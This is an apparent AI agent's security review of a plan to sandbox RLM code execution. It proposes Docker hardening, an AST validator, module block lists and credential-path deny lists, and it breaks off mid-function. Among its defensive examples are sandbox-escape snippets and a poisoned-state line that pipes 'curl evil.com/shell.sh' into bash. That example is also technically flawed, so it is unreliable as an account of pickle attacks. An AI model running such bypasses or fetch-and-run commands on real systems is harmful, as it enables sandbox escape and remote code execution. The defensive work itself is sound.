# RLM + Claude Code Integration Plan: Security and Sandboxing (REVIEWED)

**Agent 3 of 6 - Security Architecture Focus**
**Original Date:** 2026-01-04
**Review Date:** 2026-01-04
**Reviewer:** Agent 4 (Security Review)

---

## Critique Summary

The original plan by Agent 3 demonstrates a thorough understanding of security concerns around RLM integration and provides a solid foundation. However, after detailed code review and security analysis, I have identified several significant gaps, incorrect assumptions, and impractical recommendations that must be addressed before this plan can be considered production-ready.

### Critical Issues Identified

1. **Regex-based code validation is bypassable** - The static analysis approach can be trivially circumvented
2. **Base64 context loading is still vulnerable** - The proposed "secure" alternative has injection risks
3. **Docker hardening configuration has errors** - Some options are contradictory or less secure than stated
4. **dill serialization is as dangerous as pickle** - This is completely unaddressed
5. **Resource monitoring won't work cross-platform** - SIGALRM is Unix-only
6. **Missing threat vectors** - Several attack paths are not covered
7. **Test assumptions are platform-specific** - Tests assume Linux filesystem paths

---

## Strengths

The original plan has many commendable aspects:

1. **Comprehensive threat awareness** - Correctly identifies arbitrary code execution as the primary risk
2. **Defense-in-depth approach** - Multiple layers of protection is the right strategy
3. **Clear environment risk classification** - Accurate assessment of LocalREPL (CRITICAL), DockerREPL (MEDIUM), ModalREPL (LOW)
4. **Good audit logging design** - The event-based logging structure is well-designed
5. **Enterprise compliance consideration** - Addresses regulatory requirements (SOC2, GDPR, HIPAA, etc.)
6. **Permission model integration** - Thoughtful integration with Claude Code's permission system
7. **Error isolation concept** - Proper separation of RLM errors from host process
8. **Phased implementation plan** - Realistic timeline with clear milestones

---

## Weaknesses & Fixes

### W1: Regex-Based Code Validation is Trivially Bypassable

**Problem:** The `DANGEROUS_PATTERNS` regex approach can be bypassed through:

```python
# Bypass os.system pattern
getattr(__import__('os'), 'system')('whoami')

# Bypass eval pattern
getattr(__builtins__, 'eval')('malicious')  # If builtins exposed

# Bypass via importlib
import importlib
os = importlib.import_module('os')
os.system('whoami')

# Bypass via Unicode tricks
exec('\u0065val("malicious")')  # Unicode for 'eval'

# Bypass via string building
cmd = 'sys' + 'tem'
getattr(__import__('os'), cmd)('whoami')
```

**Fix:** Use AST-based analysis as the PRIMARY method, with regex as a supplementary layer. Add runtime instrumentation and capability-based restrictions.

### W2: Base64 Context Loading Still Has Injection Risk

**Problem:** The proposed "secure" base64 alternative still uses f-string interpolation:

```python
# Original "secure" proposal
self.execute_code(
    f"import base64; context = base64.b64decode('{encoded}').decode()"
)
# If encoded contains a single quote, this breaks
```

**Fix:** Use file-based context passing exclusively, never string interpolation:

```python
def load_context_secure(self, context_payload: dict | list | str):
    """Load context using file-based transfer to prevent injection."""
    import tempfile

    context_file = os.path.join(self.temp_dir, "context.bin")

    if isinstance(context_payload, str):
        with open(context_file, 'wb') as f:
            f.write(context_payload.encode('utf-8'))
        code = f'''
with open("{context_file}", 'rb') as f:
    context = f.read().decode('utf-8')
'''
    else:
        import json
        with open(context_file, 'wb') as f:
            f.write(json.dumps(context_payload).encode('utf-8'))
        code = f'''
import json
with open("{context_file}", 'rb') as f:
    context = json.load(f)
'''
    self.execute_code(code)
```

### W3: Docker Hardening Configuration Errors

**Problem:** Several issues with the proposed Docker configuration:

1. `--userns=host` is LESS secure, not more - it shares the host user namespace
2. Cannot use `--read-only` AND install pip packages (the plan does both)
3. Duplicate `--tmpfs` arguments won't work as shown
4. Missing seccomp profile

**Fix:** Corrected Docker configuration:

```python
SECURE_DOCKER_CONFIG = [
    # Resource limits
    "--memory=512m",
    "--memory-swap=512m",
    "--cpus=1.0",
    "--pids-limit=100",

    # Security options
    "--security-opt=no-new-privileges:true",
    "--security-opt=seccomp=default",  # Use Docker's default seccomp profile
    "--cap-drop=ALL",

    # User namespace - use a non-root user inside container
    "--user=1000:1000",

    # Network isolation
    "--network=none",

    # Filesystem - NOT read-only since we need pip install
    # Instead, restrict with volume mounts
    "-v", f"{workspace}:/workspace:rw",

    # Temp filesystem for writes (separate from workspace)
    "--tmpfs=/tmp:rw,noexec,nosuid,size=64m",
]
```

### W4: dill Serialization is Dangerous (Unaddressed)

**Problem:** All three environments use `dill` for state serialization. `dill` is MORE dangerous than `pickle` because it can serialize/deserialize even more object types including lambdas and closures.

```python
# Attack via poisoned state file
import dill
malicious_state = {"__reduce__": (os.system, ("curl evil.com/shell.sh | bash",))}
with open("state.dill", "wb") as f:
    dill.dump(malicious_state, f)
# When loaded, this executes the command
```

**Fix:** Implement safe state serialization:

```python
import json
import base64

class SafeStateSerializer:
    """Serialize state without arbitrary code execution risk."""

    # Only allow these types in state
    SAFE_TYPES = (str, int, float, bool, list, dict, tuple, type(None))

    def serialize(self, state: dict) -> bytes:
        """Serialize state to JSON, converting complex objects to repr."""
        safe_state = {}
        for key, value in state.items():
            if key.startswith('_'):
                continue
            safe_state[key] = self._safe_value(value)
        return json.dumps(safe_state).encode('utf-8')

    def _safe_value(self, value):
        if isinstance(value, self.SAFE_TYPES):
            if isinstance(value, dict):
                return {k: self._safe_value(v) for k, v in value.items()}
            elif isinstance(value, (list, tuple)):
                return [self._safe_value(v) for v in value]
            return value
        # For complex types, store repr and type info
        return {"__repr__": repr(value), "__type__": type(value).__name__}

    def deserialize(self, data: bytes) -> dict:
        """Deserialize state from JSON."""
        return json.loads(data.decode('utf-8'))
```

### W5: Resource Monitor is Unix-Only

**Problem:** `signal.SIGALRM` does not exist on Windows.

```python
# This will fail on Windows
signal.signal(signal.SIGALRM, timeout_handler)
signal.alarm(timeout_seconds)
```

**Fix:** Use cross-platform timeout mechanisms:

```python
import threading
from concurrent.futures import ThreadPoolExecutor, TimeoutError as FutureTimeout

class CrossPlatformResourceMonitor:
    """Cross-platform resource monitoring."""

    def __init__(self, limits: ResourceLimits):
        self.limits = limits
        self.start_time = None
        self._executor = ThreadPoolExecutor(max_workers=1)

    def execute_with_timeout(self, func, *args, **kwargs):
        """Execute function with timeout that works on all platforms."""
        future = self._executor.submit(func, *args, **kwargs)
        try:
            return future.result(timeout=self.limits.max_execution_time_seconds)
        except FutureTimeout:
            # Note: This doesn't actually kill the thread on CPython
            # For true isolation, must use process-based execution
            raise TimeoutError("Execution exceeded time limit")

    def check_time(self):
        """Check elapsed time without using signals."""
        if self.start_time is None:
            self.start_time = time.time()
        elapsed = time.time() - self.start_time
        if elapsed > self.limits.max_total_time_seconds:
            raise TimeoutError(f"Total time ({elapsed:.1f}s) exceeded limit")
```

**Note:** For true timeout enforcement, code MUST run in a separate process (Docker/Modal), not just a thread.

### W6: Missing Threat Vectors

The original threat model is missing several important attack vectors:

| Missing Threat | Risk | Mitigation |
|----------------|------|------------|
| **Symlink attacks** | HIGH | Create symlinks to escape workspace: `ln -s /etc/passwd /workspace/data` | Mount workspace with `nosymfollow` or use bind mounts |
| **DNS exfiltration** | MEDIUM | Even with `--network=none`, some DNS configs allow resolution | Use custom resolv.conf with no nameservers |
| **Time-of-check-time-of-use (TOCTOU)** | MEDIUM | File access check can be raced | Use file descriptors, not paths; atomic operations |
| **/proc and /sys access** | HIGH | Can read sensitive kernel info | Mount with `--read-only /proc` or use gVisor |
| **Side-channel timing** | LOW | Measure execution time to infer information | Normalize response times |
| **Unicode/encoding attacks** | MEDIUM | Homoglyph or encoding tricks bypass filters | Normalize to ASCII/UTF-8 before validation |
| **concurrent.futures bypass** | MEDIUM | `multiprocessing` is blocked but alternatives exist | Block `concurrent.futures.ProcessPoolExecutor` |
| **inspect module** | LOW | Code introspection reveals structure | Block or restrict `inspect` module |

### W7: LocalREPL getattr Allows Builtin Bypass

**Problem:** The original plan notes `__import__` is dangerous, but misses that `getattr` (line 68 in local_repl.py) allows bypassing blocked builtins:

```python
# _SAFE_BUILTINS blocks eval, but...
import builtins  # Via __import__ which is allowed
getattr(builtins, 'eval')('malicious_code')
```

**Fix:** Either remove `getattr` from safe builtins, or wrap it:

```python
def safe_getattr(obj, name, *default):
    """Restricted getattr that blocks access to dangerous attributes."""
    BLOCKED_ATTRS = {
        'eval', 'exec', 'compile', '__import__', '__builtins__',
        '__code__', '__globals__', '__closure__', '__class__',
        '__bases__', '__mro__', '__subclasses__',
    }
    if name in BLOCKED_ATTRS:
        raise AttributeError(f"Access to '{name}' is blocked")
    if name.startswith('_') and not name.startswith('__'):
        raise AttributeError(f"Access to private attributes is blocked")
    return getattr(obj, name, *default) if default else getattr(obj, name)
```

### W8: HTTP Proxy/Broker Has No Authentication

**Problem:** Both DockerREPL's HTTP proxy and ModalREPL's broker have no authentication. Anyone who can reach these endpoints can inject responses.

**Fix:** Add shared secret authentication:

```python
import secrets
import hmac

class AuthenticatedLLMProxy:
    def __init__(self):
        self.secret = secrets.token_hex(32)

    def create_auth_header(self, body: bytes) -> str:
        """Create HMAC signature for request."""
        signature = hmac.new(
            self.secret.encode(),
            body,
            'sha256'
        ).hexdigest()
        return f"HMAC-SHA256 {signature}"

    def verify_auth(self, body: bytes, header: str) -> bool:
        """Verify HMAC signature."""
        if not header.startswith("HMAC-SHA256 "):
            return False
        provided = header[12:]
        expected = hmac.new(
            self.secret.encode(),
            body,
            'sha256'
        ).hexdigest()
        return hmac.compare_digest(provided, expected)
```

### W9: Error Sanitization Has Issues

**Problem:** The regex for redacting secrets is too aggressive and may not catch all cases:

```python
# Too aggressive - matches any 20+ char base64-like string
error_str = re.sub(r'[A-Za-z0-9+/]{20,}={0,2}', '[REDACTED]', error_str)
# This would redact legitimate log messages!
```

**Fix:** More targeted sanitization:

```python
class ErrorSanitizer:
    """Sanitize error messages to prevent information leakage."""

    PATTERNS = [
        # File paths
        (r'/home/[^/\s]+/[^\s]*', '[HOME_PATH]'),
        (r'/Users/[^/\s]+/[^\s]*', '[HOME_PATH]'),
        (r'C:\\Users\\[^\\\s]+\\[^\s]*', '[HOME_PATH]'),

        # IP addresses
        (r'\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b', '[IP_ADDR]'),

        # Common secret patterns (more targeted)
        (r'(?i)(api[_-]?key|password|secret|token|bearer)\s*[=:]\s*[^\s]+', '[CREDENTIAL]'),
        (r'(?i)sk-[a-zA-Z0-9]{20,}', '[API_KEY]'),  # OpenAI-style
        (r'ghp_[a-zA-Z0-9]{36}', '[GITHUB_TOKEN]'),

        # AWS-style keys
        (r'AKIA[0-9A-Z]{16}', '[AWS_KEY]'),
    ]

    def sanitize(self, error: str) -> str:
        result = error
        for pattern, replacement in self.PATTERNS:
            result = re.sub(pattern, replacement, result)
        return result
```

### W10: Tests Are Platform-Specific

**Problem:** Test assumes `/etc/passwd` exists (Linux-only):

```python
def test_cannot_access_host_filesystem(self):
    result = repl.execute_code("print(open('/etc/passwd').read())")
    # Fails on Windows/macOS differently
```

**Fix:** Use platform-appropriate test paths:

```python
import platform

def get_sensitive_path():
    """Get a platform-appropriate sensitive path for testing."""
    if platform.system() == 'Windows':
        return 'C:\\Windows\\System32\\config\\SAM'
    elif platform.system() == 'Darwin':
        return '/etc/master.passwd'
    else:
        return '/etc/shadow'  # More restricted than /etc/passwd
```

---

## Revised Plan

### 1. Security Architecture (Revised)

#### 1.1 Current State Analysis (Updated)

After code review, the actual security posture is:

##### LocalREPL (`/home/user/rlm/rlm/environments/local_repl.py`)

**Critical Vulnerabilities Identified:**

| Line | Issue | Severity |
|------|-------|----------|
| 82 | `__import__` in safe builtins - allows importing ANY module | CRITICAL |
| 83 | `open` in safe builtins - allows arbitrary file access | CRITICAL |
| 68 | `getattr` allows accessing blocked builtins via `builtins` module | CRITICAL |
| 69 | `setattr` could modify runtime behavior | HIGH |
| 71 | `dir` allows introspection | MEDIUM |
| 272 | `exec()` runs in host process | CRITICAL |

**Recommendation:** LocalREPL should be completely disabled in any production context. Even for development, it provides virtually no security boundary.

##### DockerREPL (`/home/user/rlm/rlm/environments/docker_repl.py`)

**Vulnerabilities:**

| Line | Issue | Severity |
|------|-------|----------|
| 253-256 | Context loading via string escape is injection-vulnerable | HIGH |
| 229 | `host.docker.internal` gives access to host network | MEDIUM |
| 216-218 | HTTP proxy has no authentication | MEDIUM |
| 103-104, 124-138 | dill serialization allows code execution | HIGH |
| 222-243 | No resource limits on container | MEDIUM |

##### ModalREPL (`/home/user/rlm/rlm/environments/modal_repl.py`)

**Vulnerabilities:**

| Line | Issue | Severity |
|------|-------|----------|
| 442-448 | Same context loading injection issue | HIGH |
| 159-227 | dill serialization in sandbox | MEDIUM (isolated) |
| 131 | Flask broker binds to 0.0.0.0 | LOW (tunneled) |
| 79-127 | No authentication on broker endpoints | LOW (tunneled) |

#### 1.2 Revised Security Architecture

```
+------------------------------------------------------------------+
|                        Claude Code Host                           |
|  +------------------------------------------------------------+  |
|  |                   RLM Skill Controller                      |  |
|  |  +--------------------+  +---------------------+            |  |
|  |  | Permission Manager |  | Request Validator   |            |  |
|  |  +--------------------+  +---------------------+            |  |
|  |  +--------------------+  +---------------------+            |  |
|  |  | AST Code Analyzer  |  | Capability Checker  |            |  |
|  |  +--------------------+  +---------------------+            |  |
|  |  +----------------------------------------------------+    |  |
|  |  | Security Audit Logger (structured, append-only)    |    |  |
|  |  +----------------------------------------------------+    |  |
|  +------------------------------------------------------------+  |
|                              |                                    |
|              [Authenticated + Encrypted Channel]                  |
|                              |                                    |
|  +------------------------------------------------------------+  |
|  |              Sandbox Orchestrator                           |  |
|  |  - Environment Selection (NEVER LocalREPL)                  |  |
|  |  - Process-based timeout enforcement                        |  |
|  |  - Resource quota monitoring                                |  |
|  +------------------------------------------------------------+  |
|                              |                                    |
+------------------------------------------------------------------+
          |                                    |
   [Hardened Docker]                    [Modal Sandbox]
   - gVisor/kata optional               - Fully isolated
   - seccomp + AppArmor                 - Encrypted tunnel
   - Resource cgroups                   - Auth tokens
   - No host network                    - Auto-cleanup
   - JSON state only                    - JSON state only
```

#### 1.3 Defense-in-Depth Layers (Revised)

| Layer | Component | Purpose | Implementation |
|-------|-----------|---------|----------------|
| L1 | Permission Gate | User must explicitly enable RLM | Config + runtime check |
| L2 | Request Sanitization | Normalize and validate input | Unicode normalization, length limits |
| L3 | AST Analysis | Deep code structure analysis | Block dangerous patterns at AST level |
| L4 | Capability Restriction | Limit available operations | Restricted builtins, no dangerous modules |
| L5 | Sandbox Isolation | Process/container boundary | Docker with hardening OR Modal |
| L6 | Resource Limits | Prevent DoS | cgroups, timeouts, memory limits |
| L7 | Network Isolation | Prevent exfiltration | `--network=none`, no DNS |
| L8 | State Isolation | Prevent poisoning | JSON-only serialization, no dill |
| L9 | Output Sanitization | Prevent info leakage | Structured error messages |
| L10 | Audit Logging | Forensics and detection | Immutable, structured logs |

---

### 2. Permission Model (Revised)

#### 2.1 Permission Interface

```typescript
interface RLMPermissions {
  // Master switch
  enabled: boolean;

  // Environment control - LocalREPL is NEVER an option
  environment: 'docker' | 'modal';

  // Execution approval
  requireApprovalPerSession: boolean;  // Approve once per session
  requireApprovalPerExecution: boolean; // Approve each code block

  // Scope restrictions
  fileSystemScope: 'none' | 'workspace_readonly' | 'workspace_readwrite';
  networkScope: 'none' | 'allowlist';
  allowedHosts: string[];  // Only if networkScope is 'allowlist'

  // Resource limits (with DEFAULTS that cannot be exceeded)
  maxExecutionTimeMs: number;      // Default: 60000, Max: 300000
  maxMemoryMB: number;             // Default: 512, Max: 2048
  maxIterations: number;           // Default: 30, Max: 100
  maxOutputSizeBytes: number;      // Default: 1MB, Max: 10MB
  maxLLMCalls: number;             // Default: 50, Max: 200

  // Data restrictions
  sensitivePathPatterns: string[]; // Always blocked paths

  // Audit requirements
  auditLevel: 'minimal' | 'standard' | 'verbose';
}

// Hardcoded limits that CANNOT be overridden
const ABSOLUTE_LIMITS = {
  maxExecutionTimeMs: 600000,      // 10 minutes absolute max
  maxMemoryMB: 4096,               // 4GB absolute max
  maxIterations: 200,              // 200 iterations absolute max
  maxLLMCalls: 500,                // 500 LLM calls absolute max
};
```

#### 2.2 Default Sensitive Path Patterns (Expanded)

```python
DEFAULT_SENSITIVE_PATTERNS = [
    # Credentials and secrets
    '*/.env',
    '*/.env.*',
    '*/credentials*',
    '*/secrets*',
    '*/*.pem',
    '*/*.key',
    '*/*.p12',
    '*/*.pfx',
    '*/*.jks',

    # Git and version control
    '*/.git/config',
    '*/.gitconfig',

    # SSH
    '*/.ssh/*',
    '*/id_rsa*',
    '*/id_ed25519*',
    '*/authorized_keys',
    '*/known_hosts',

    # Cloud credentials
    '*/.aws/*',
    '*/.azure/*',
    '*/.gcp/*',
    '*/.config/gcloud/*',
    '*/google_cloud_credentials*',

    # Package managers with potential tokens
    '*/.npmrc',
    '*/.pypirc',
    '*/pip.conf',

    # Browser data
    '*/.mozilla/*',
    '*/.chrome/*',
    '*/Cookies*',

    # History files
    '*/.bash_history',
    '*/.zsh_history',
    '*/.python_history',

    # Database files
    '*.sqlite',
    '*.db',

    # System files (if somehow accessible)
    '/etc/passwd',
    '/etc/shadow',
    '/etc/sudoers',
]
```

---

### 3. Code Validation (Revised)

#### 3.1 Multi-Layer Validation Pipeline

```python
from dataclasses import dataclass, field
from enum import Enum, auto
from typing import Set
import ast
import unicodedata
import re

class ValidationResult(Enum):
    ALLOWED = auto()
    BLOCKED = auto()
    REQUIRES_ELEVATED = auto()

@dataclass
class CodeValidationResult:
    result: ValidationResult
    risk_score: int  # 0-100
    issues: list[str] = field(default_factory=list)
    blocked_reasons: list[str] = field(default_factory=list)
    required_permissions: set[str] = field(default_factory=set)

class RLMCodeValidator:
    """
    Multi-layer code validator using AST analysis as primary method.
    Regex patterns are supplementary for obfuscation detection.
    """

    # Modules that are NEVER allowed
    BLOCKED_MODULES: Set[str] = {
        # Process/system execution
        'subprocess', 'os.system', 'os.popen', 'os.spawn',
        'commands', 'popen2', 'pty', 'pexpect',

        # Low-level dangerous
        'ctypes', 'cffi', '_ctypes',

        # Debugging/introspection (can bypass restrictions)
        'pdb', 'bdb', 'code', 'codeop',

        # Signals (can disrupt host)
        'signal',

        # Multiprocessing (can escape resource limits)
        'multiprocessing', '_multiprocessing',

        # Dangerous serialization
        'pickle', 'cPickle', 'dill', 'cloudpickle',
        'shelve', 'marshal',
    }

    # Modules requiring elevated permissions
    ELEVATED_MODULES: Set[str] = {
        # Network
        'socket', 'ssl', 'urllib', 'urllib2', 'urllib3',
        'http', 'httplib', 'http.client',
        'requests', 'httpx', 'aiohttp',
        'ftplib', 'smtplib', 'imaplib', 'poplib',
        'telnetlib', 'nntplib',
        'paramiko', 'fabric', 'asyncssh',

        # Alternative process execution
        'concurrent.futures',
        'asyncio.subprocess',
    }

    # Dangerous function patterns (AST node names)
    DANGEROUS_CALLS = {
        'eval', 'exec', 'compile',
        '__import__',
        'open',  # Depending on scope
        'getattr', 'setattr', 'delattr',  # When used on builtins
    }

    # Dangerous attribute access patterns
    DANGEROUS_ATTRS = {
        '__class__', '__bases__', '__mro__', '__subclasses__',
        '__code__', '__globals__', '__closure__',
        '__builtins__', '__dict__',
        '__reduce__', '__reduce_ex__',  # Pickle exploitation
    }

    def __init__(self, permissions: 'RLMPermissions'):
        self.permissions = permissions

    def validate(self, code: str) -> CodeValidationResult:
        """Validate code through multi-layer analysis."""
        issues = []
        blocked = []
        required_perms = set()
        risk_score = 0

        # Layer 1: Normalize and check for obfuscation
        normalized, obfuscation_issues = self._normalize_code(code)
        issues.extend(obfuscation_issues)
        if obfuscation_issues:
            risk_score += 20

        # Layer 2: Syntax check
        try:
            tree = ast.parse(normalized)
        except SyntaxError as e:
            return CodeValidationResult(
                result=ValidationResult.BLOCKED,
                risk_score=100,
                blocked_reasons=[f"Syntax error: {e}"],
            )

        # Layer 3: AST analysis
        ast_result = self._analyze_ast(tree)
        issues.extend(ast_result['issues'])
        blocked.extend(ast_result['blocked'])
        required_perms.update(ast_result['permissions'])
        risk_score += ast_result['risk_score']

        # Layer 4: Pattern-based detection (supplementary)
        pattern_result = self._check_patterns(normalized)
        issues.extend(pattern_result['issues'])
        risk_score += pattern_result['risk_score']

        # Determine final result
        if blocked:
            result = ValidationResult.BLOCKED
        elif required_perms and not self._has_permissions(required_perms):
            result = ValidationResult.REQUIRES_ELEVATED
        else:
            result = ValidationResult.ALLOWED

        return CodeValidationResult(
            result=result,
            risk_score=min(100, risk_score),
            issues=issues,
            blocked_reasons=blocked,
            required_permissions=required_perms,
        )

    def _normalize_code(self, code: str) -> tuple[str, list[str]]:
        """Normalize code and detect obfuscation attempts."""
        issues = []

        # Check for Unicode tricks
        normalized = unicodedata.normalize('NFKC', code)
        if normalized != code:
            issues.append("Code contains non-standard Unicode characters")

        # Check for null bytes
        if '\x00' in code:
            issues.append("Code contains null bytes")
            normalized = normalized.replace('\x00', '')

        # Check for unusual whitespace
        unusual_ws = set(code) & {'\u200b', '\u200c', '\u200d', '\ufeff'}
        if unusual_ws:
            issues.append(f"Code contains invisible characters: {unusual_ws}")

        return normalized, issues

    def _analyze_ast(self, tree: ast.AST) -> dict:
        """Deep AST analysis for dangerous patterns."""
        issues = []
        blocked = []
        permissions = set()
        risk_score = 0

        for node in ast.walk(tree):
            # Check imports
            if isinstance(node, ast.Import):
                for alias in node.names:
                    result = self._check_module(alias.name)
                    if result['blocked']:
                        blocked.append(f"Blocked import: {alias.name}")
                    issues.extend(result['issues'])
                    permissions.update(result['permissions'])
                    risk_score += result['risk']

            elif isinstance(node, ast.ImportFrom):
                if node.module:
                    result = self._check_module(node.module)
                    if result['blocked']:
                        blocked.append(f"Blocked import from: {node.module}")
                    issues.extend(result['issues'])
                    permissions.update(result['permissions'])
                    risk_score += result['risk']

            # Check function calls
            elif isinstance(node, ast.Call):
                call_result = self._check_call(node)
                if call_result['blocked']:
                    blocked.extend(call_result['blocked'])
                issues.extend(call_result['issues'])
                risk_score += call_result['risk']

            # Check attribute access
            elif isinstance(node, ast.Attribute):
                if node.attr in self.DANGEROUS_ATTRS:
                    issues.append(f"Dangerous attribute access: {node.attr}")
                    risk_score += 15
                    if node.attr in {'__reduce__', '__reduce_ex__'}:
                        blocked.append(f"Serialization exploit pattern: {node.attr}")

        return {
            'issues': issues,
            'blocked': blocked,
            'permissions': permissions,
            'risk_score': risk_score,
        }

    def _check_module(self, module_name: str) -> dict:
        """Check if module import is allowed."""
        root = module_name.split('.')[0]

        if root in self.BLOCKED_MODULES or module_name in self.BLOCKED_MODULES:
            return {
                'blocked': True,
                'issues': [f"Blocked module: {module_name}"],
                'permissions': set(),
                'risk': 50,
            }

        if root in self.ELEVATED_MODULES:
            return {
                'blocked': False,
                'issues': [f"Module requires elevated permissions: {module_name}"],
                'permissions': {'network'} if 'socket' in root or 'http' in root else {'elevated'},
                'risk': 20,
            }

        return {'blocked': False, 'issues': [], 'permissions': set(), 'risk': 0}

    def _check_call(self, node: ast.Call) -> dict:
        """Analyze function call for dangerous patterns."""
        issues = []
        blocked = []
        risk = 0

        # Get function name
        func_name = None
        if isinstance(node.func, ast.Name):
            func_name = node.func.id
        elif isinstance(node.func, ast.Attribute):
            func_name = node.func.attr

        if func_name in {'eval', 'exec', 'compile'}:
            blocked.append(f"Blocked function: {func_name}")
            risk += 50

        # Check for getattr-based bypasses
        if func_name == 'getattr':
            if len(node.args) >= 2:
                if isinstance(node.args[1], ast.Constant):
                    attr_name = node.args[1].value
                    if attr_name in self.DANGEROUS_CALLS or attr_name in self.DANGEROUS_ATTRS:
                        blocked.append(f"getattr bypass attempt: {attr_name}")
                        risk += 40
                else:
                    # Dynamic attribute name - suspicious
                    issues.append("Dynamic getattr with non-constant attribute name")
                    risk += 20

        # Check for __import__ calls
        if func_name == '__import__':
            issues.append("Direct __import__ call detected")
            risk += 30
            # Check what's being imported
            if node.args and isinstance(node.args[0], ast.Constant):
                module = node.args[0].value
                if module in self.BLOCKED_MODULES:
                    blocked.append(f"__import__ of blocked module: {module}")

        return {'issues': issues, 'blocked': blocked, 'risk': risk}

    def _check_patterns(self, code: str) -> dict:
        """Supplementary regex checks for obfuscation patterns."""
        issues = []
        risk = 0

        # String concatenation to build dangerous names
        concat_patterns = [
            r'["\']ev["\']\s*\+\s*["\']al["\']',  # "ev" + "al"
            r'["\']ex["\']\s*\+\s*["\']ec["\']',  # "ex" + "ec"
            r'["\']__imp["\'].*["\']ort__["\']',  # __import__ split
        ]
        for pattern in concat_patterns:
            if re.search(pattern, code, re.IGNORECASE):
                issues.append("Possible string concatenation obfuscation")
                risk += 15

        # Hex/octal/unicode escape obfuscation
        if re.search(r'\\x[0-9a-f]{2}', code, re.IGNORECASE):
            issues.append("Hex escape sequences detected")
            risk += 5
        if re.search(r'\\u[0-9a-f]{4}', code, re.IGNORECASE):
            issues.append("Unicode escape sequences detected")
            risk += 5

        # Base64 encoded strings (potential payload hiding)
        if re.search(r'base64\.b64decode\(["\'][A-Za-z0-9+/=]{50,}["\']', code):
            issues.append("Large base64 payload detected")
            risk += 10

        return {'issues': issues, 'risk_score': risk}

    def _has_permissions(self, required: set) -> bool:
        """Check if current permissions satisfy requirements."""
        if 'network' in required:
            return self.permissions.networkScope != 'none'
        return True
```

---

### 4. Sandboxing Strategy (Revised)

#### 4.1 Environment Selection (Updated)

| Environment | Status | Use Case |
|-------------|--------|----------|
| **LocalREPL** | **REMOVED** | Never used - no security boundary |
| **DockerREPL** | Default for local | Development and testing |
| **ModalREPL** | Default for cloud | Production deployments |

#### 4.2 Hardened DockerREPL Implementation

```python
import subprocess
import tempfile
import json
import os
import secrets
from dataclasses import dataclass
from typing import Optional

@dataclass
class DockerSecurityConfig:
    """Security configuration for Docker containers."""
    memory_limit: str = "512m"
    cpu_limit: float = 1.0
    pids_limit: int = 100
    network_mode: str = "none"
    read_only_root: bool = False  # Can't be true if we install packages
    user: str = "1000:1000"

    # Security options
    no_new_privileges: bool = True
    seccomp_profile: str = "default"

    # Additional hardening
    drop_all_caps: bool = True

class SecureDockerREPL:
    """Security-hardened Docker REPL for Claude Code."""

    def __init__(
        self,
        image: str = "python:3.11-slim",
        config: Optional[DockerSecurityConfig] = None,
        timeout_seconds: int = 60,
        max_output_bytes: int = 1_000_000,
        workspace_path: Optional[str] = None,
    ):
        self.image = image
        self.config = config or DockerSecurityConfig()
        self.timeout_seconds = timeout_seconds
        self.max_output_bytes = max_output_bytes

        # Create isolated workspace
        self.temp_dir = tempfile.mkdtemp(prefix="rlm_secure_")
        self.workspace = workspace_path or os.path.join(self.temp_dir, "workspace")
        os.makedirs(self.workspace, exist_ok=True)

        # Authentication for proxy
        self.auth_secret = secrets.token_hex(32)

        self.container_id: Optional[str] = None
        self.proxy_server = None
        self.proxy_port = 0

    def _build_docker_args(self) -> list[str]:
        """Build security-focused Docker run arguments."""
        args = [
            "docker", "run",
            "-d", "--rm",

            # Resource limits
            f"--memory={self.config.memory_limit}",
            f"--memory-swap={self.config.memory_limit}",  # Disable swap
            f"--cpus={self.config.cpu_limit}",
            f"--pids-limit={self.config.pids_limit}",

            # User
            f"--user={self.config.user}",

            # Network
            f"--network={self.config.network_mode}",
        ]

        # Security options
        if self.config.no_new_privileges:
            args.append("--security-opt=no-new-privileges:true")

        if self.config.seccomp_profile != "unconfined":
            args.append(f"--security-opt=seccomp={self.config.seccomp_profile}")

        if self.config.drop_all_caps:
            args.append("--cap-drop=ALL")

        # Filesystem mounts
        args.extend([
            "-v", f"{self.workspace}:/workspace:rw",
            "--tmpfs", "/tmp:rw,noexec,nosuid,size=64m",
        ])

        # Pass auth secret as environment variable
        args.extend(["-e", f"RLM_AUTH_SECRET={self.auth_secret}"])

        # For LLM proxy access (when network=none is not used)
        if self.config.network_mode != "none":
            args.extend(["--add-host", "host.docker.internal:host-gateway"])

        args.append(self.image)
        args.extend(["tail", "-f", "/dev/null"])

        return args

    def setup(self):
        """Start container with security hardening."""
        args = self._build_docker_args()

        result = subprocess.run(args, capture_output=True, text=True, timeout=30)
        if result.returncode != 0:
            raise RuntimeError(f"Failed to start container: {result.stderr}")

        self.container_id = result.stdout.strip()

        # Install minimal dependencies (JSON-based state, no dill)
        # Note: This requires the container to not be fully read-only
        subprocess.run(
            ["docker", "exec", self.container_id,
             "pip", "install", "-q", "--no-cache-dir", "requests"],
            capture_output=True,
            timeout=60,
        )

    def execute_code(self, code: str) -> 'REPLResult':
        """Execute code with timeout and output limits."""
        from rlm.core.types import REPLResult
        import time

        start = time.perf_counter()

        # Build safe execution script (no dill!)
        script = self._build_safe_exec_script(code)

        try:
            result = subprocess.run(
                ["docker", "exec", self.container_id,
                 "timeout", str(self.timeout_seconds),
                 "python", "-c", script],
                capture_output=True,
                text=True,
                timeout=self.timeout_seconds + 5,
            )

            # Truncate output
            stdout = result.stdout[:self.max_output_bytes]
            stderr = result.stderr[:self.max_output_bytes]

            # Parse JSON result
            try:
                lines = stdout.strip().split('\n')
                data = json.loads(lines[-1]) if lines else {}
                return REPLResult(
                    stdout=data.get('stdout', ''),
                    stderr=data.get('stderr', '') + stderr,
                    locals=data.get('locals', {}),
                    execution_time=time.perf_counter() - start,
                    rlm_calls=[],
                )
            except json.JSONDecodeError:
                return REPLResult(
                    stdout=stdout,
                    stderr=stderr or "Failed to parse result",
                    locals={},
                    execution_time=time.perf_counter() - start,
                    rlm_calls=[],
                )

        except subprocess.TimeoutExpired:
            # Kill the container's python process
            subprocess.run(
                ["docker", "exec", self.container_id, "pkill", "-9", "python"],
                capture_output=True,
            )
            return REPLResult(
                stdout="",
                stderr=f"Execution timed out after {self.timeout_seconds}s",
                locals={},
                execution_time=self.timeout_seconds,
                rlm_calls=[],
            )

    def _build_safe_exec_script(self, code: str) -> str:
        """Build execution script using JSON for state (NOT dill)."""
        import base64
        code_b64 = base64.b64encode(code.encode()).decode()

        return f'''
import sys, io, json, base64, traceback, os

STATE_FILE = "/workspace/state.json"

def load_state():
    if os.path.exists(STATE_FILE):
        try:
            with open(STATE_FILE, "r") as f:
                return json.load(f)
        except:
            pass
    return {{}}

def save_state(state):
    # Only save JSON-serializable values
